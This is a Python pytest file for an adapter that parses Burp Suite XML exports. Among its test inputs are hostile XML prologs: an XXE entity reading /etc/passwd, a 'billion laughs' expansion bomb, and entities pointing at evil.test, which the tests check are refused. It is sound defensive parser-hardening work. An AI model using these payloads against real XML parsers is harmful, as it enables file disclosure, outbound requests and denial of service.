"""Burp "Save items" XML adapter: fixture parsing and hostile XML."""

from __future__ import annotations

import base64
import contextlib
from pathlib import Path
from urllib.parse import urlsplit

import pytest
from hypothesis import given
from hypothesis import strategies as st

from rtic.ingestion.base import AdapterError, HttpObservation, RejectedRow
from rtic.ingestion.burp import BurpAdapter

FIXTURE = Path(__file__).resolve().parents[2] / "fixtures" / "synthetic" / "web-a.burp.xml"


def parse(data: bytes) -> list[HttpObservation | RejectedRow]:
    return list(BurpAdapter().parse(data))


def item(request: bytes, response: bytes = b"", *, url: str = "https://app.example.test/x") -> str:
    return (
        f"<item><time>Sun Nov 01 10:00:00 UTC 2026</time><url><![CDATA[{url}]]></url>"
        f'<request base64="true">{base64.b64encode(request).decode()}</request>'
        f'<response base64="true">{base64.b64encode(response).decode()}</response></item>'
    )


def doc(*items: str, prolog: str = "") -> bytes:
    return f'<?xml version="1.0"?>{prolog}<items burpVersion="t">{"".join(items)}</items>'.encode()


def test_fixture_parses_like_the_har_it_was_made_from() -> None:
    out = parse(FIXTURE.read_bytes())
    obs = [o for o in out if isinstance(o, HttpObservation)]
    rej = [o for o in out if isinstance(o, RejectedRow)]
    assert len(obs) == 14 and len(rej) == 2
    assert {r.reason for r in rej} == {
        "request is not valid base64",
        "missing, relative or oversized url",
    }
    first = obs[0]
    assert first.method == "GET" and first.url.startswith("https://app.example.test/api/items?")
    assert first.observed_at == "2026-11-01T10:00:00Z"
    assert any(k == "Authorization" and v.startswith("Bearer ") for k, v in first.request_headers)
    assert first.response_status == 200 and first.response_media_type == "application/json"
    assert first.response_body_sha256 is not None and first.response_body_size == 2
    login = next(o for o in obs if o.url.endswith("/api/login"))
    assert login.request_body is not None and "username" in login.request_body
    assert login.request_media_type == "application/json"
    gql = [o for o in obs if o.url.endswith("/graphql")]
    assert [g.graphql[0].operation_name for g in gql] == ["GetUser", "UpdateEmail", None]
    redirect = next(o for o in obs if o.url.endswith("/old"))
    assert redirect.response_status == 301 and redirect.redirect_url is not None
    plain = obs[2]  # stored with base64="false" in the fixture
    assert plain.method == "POST" and plain.request_body is not None


def test_comments_are_not_imported() -> None:
    for o in parse(FIXTURE.read_bytes()):
        if isinstance(o, HttpObservation):
            assert "comment" not in repr(o).lower()


def test_status_falls_back_to_element_and_binary_body_is_not_parsed() -> None:
    raw = (
        b"POST /up HTTP/1.1\r\nHost: app.example.test\r\nContent-Type: image/png\r\n\r\n\x89PNG\xff"
    )
    xml = (
        "<item><url>https://app.example.test/up</url><method>POST</method>"
        f'<request base64="true">{base64.b64encode(raw).decode()}</request>'
        '<status>204</status><response base64="true"></response></item>'
    )
    (o,) = parse(doc(xml))
    assert isinstance(o, HttpObservation)
    assert o.response_status == 204 and o.request_body is None
    assert any("binary" in w for w in o.warnings)


def test_method_falls_back_to_request_line() -> None:
    (o,) = parse(doc(item(b"DELETE /x HTTP/2\r\nHost: app.example.test\r\n\r\n")))
    assert isinstance(o, HttpObservation) and o.method == "DELETE"


def test_lf_only_messages_and_folded_headers() -> None:
    raw = b"GET /x HTTP/1.1\nHost: a\nX-Ok: 1\n folded continuation\nbroken line\n\n"
    (o,) = parse(doc(item(raw, b"HTTP/1.1 404 Not Found\nContent-Type: text/plain\n\nno")))
    assert isinstance(o, HttpObservation)
    assert ("X-Ok", "1") in o.request_headers and len(o.request_headers) == 2
    assert o.response_status == 404 and o.response_media_type == "text/plain"


XXE = '<!DOCTYPE items [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
LAUGHS = (
    '<!DOCTYPE items [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">'
    '<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]>'
)
PARAM_ENTITY = '<!DOCTYPE items [<!ENTITY % p SYSTEM "http://evil.test/x.dtd"> %p;]>'


@pytest.mark.parametrize(
    ("prolog", "body"),
    [
        (XXE, "<item><url>&xxe;</url></item>"),
        (LAUGHS, "<item><url>&c;</url></item>"),
        (PARAM_ENTITY, ""),
    ],
)
def test_entities_and_external_references_are_refused(prolog: str, body: str) -> None:
    with pytest.raises(AdapterError, match="refused"):
        parse(doc(body, prolog=prolog))


def test_external_dtd_is_ignored_not_fetched() -> None:
    # Expat does not load external DTDs. The conftest socket guard would fail this test on any
    # network attempt.
    prolog = '<!DOCTYPE items SYSTEM "http://evil.test/a.dtd">'
    out = parse(doc(item(b"GET / HTTP/1.1\r\n\r\n"), prolog=prolog))
    assert len(out) == 1 and isinstance(out[0], HttpObservation)


@pytest.mark.parametrize(
    ("data", "message"),
    [
        (b"<issues><issue/></issues>", "root element must be <items>"),
        (b"<items><item>", "not well-formed"),
        (b"", "not well-formed"),
        (b"\xff\xfe<x/>", "not well-formed"),
    ],
)
def test_wrong_or_broken_xml(data: bytes, message: str) -> None:
    with pytest.raises(AdapterError, match=message):
        parse(data)


def test_item_cap() -> None:
    adapter = BurpAdapter(max_entries=2)
    data = doc(*(item(b"GET / HTTP/1.1\r\n\r\n") for _ in range(3)))
    with pytest.raises(AdapterError, match="more than 2"):
        list(adapter.parse(data))


@given(st.binary(max_size=400))
def test_fuzzed_bytes_never_crash(data: bytes) -> None:
    with contextlib.suppress(AdapterError):
        parse(data)


@given(st.binary(max_size=300), st.binary(max_size=300))
def test_fuzzed_messages_never_crash(request: bytes, response: bytes) -> None:
    for o in parse(doc(item(request, response))):
        if isinstance(o, HttpObservation):
            assert o.url == "https://app.example.test/x"


GENUINE = Path(__file__).resolve().parents[2] / "fixtures" / "genuine" / "burp-community-2026.3.3"


@pytest.mark.parametrize("name", ["save-items-base64.xml", "save-items-plain.xml"])
def test_genuine_burp_community_exports(name: str) -> None:
    """Exports written by Burp Suite Community 2026.3.3 itself (fixtures/genuine/README.md)."""
    out = parse((GENUINE / name).read_bytes())
    assert all(isinstance(o, HttpObservation) for o in out) and len(out) == 9
    by_path = {urlsplit(o.url).path: o for o in out if isinstance(o, HttpObservation)}
    assert set(by_path) == {
        "/api/items",
        "/api/login",
        "/account/settings",
        "/graphql",
        "/api/feedback",
        "/old",
        "/upload",
        "/missing",
    }
    assert by_path["/graphql"].graphql[0].operation_name == "GetUser"
    assert by_path["/old"].response_status == 302 and by_path["/old"].redirect_url
    assert by_path["/missing"].response_status == 404
    login = by_path["/api/login"]
    assert login.request_media_type == "application/json" and "password" in (
        login.request_body or ""
    )
    assert ("Set-Cookie", "sid=RTICFAKE-sid-1; HttpOnly") in login.response_headers
    first = next(o for o in out if isinstance(o, HttpObservation))
    assert first.observed_at and first.observed_at.endswith("Z")  # UTC times are converted to ISO
